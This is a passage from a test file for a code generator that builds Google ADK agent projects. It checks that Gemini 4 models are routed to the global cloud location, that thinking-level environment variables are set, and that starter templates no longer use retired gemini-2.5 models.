    const compile = runPython(['-m', 'py_compile', a2aMainPath]);
    expect(compile.ok, compile.output).toBe(true);

    const envYaml = generateA2aEnvYaml(a2aConfig, 'my-proj');
    expect(envYaml).toContain('GOOGLE_CLOUD_LOCATION: "global"');
  });

  it('routes Gemini 4 models to global in agent.py and .env and aligns starter templates', () => {
    const g4Code = generateAdkPythonCode({
      ...BASE,
      model: 'gemini-4-hydrogen',
      enableThinking: true,
      thinkingLevel: 'HIGH',
    });
    expect(g4Code).toContain('model_name.startswith("gemini-4")');
    expect(g4Code).toContain('thinking_level = os.getenv("THINKING_LEVEL", "HIGH")');

    const g4Env = generateAdkEnvFile(
      { ...BASE, model: 'gemini-4-neon', enableThinking: true, thinkingLevel: 'MEDIUM' },
      'proj-1',
      'us-central1',
      'gs://bkt'
    );
    expect(g4Env).toContain('GOOGLE_CLOUD_LOCATION="global"');
    expect(g4Env).toContain('THINKING_LEVEL="MEDIUM"');

    // Starter templates upgraded off retired gemini-2.5-* and BigQuery orchestrator aligns Graphviz
    for (const tpl of TEMPLATES) {
      expect(tpl.config.model).not.toMatch(/^gemini-2\.5/);
    }
    const bqTpl = TEMPLATES.find((t) => t.id === 'gcp_bigquery_agent');
    expect(bqTpl?.config.enableGraphvizRendering).toBe(true);
  });
});
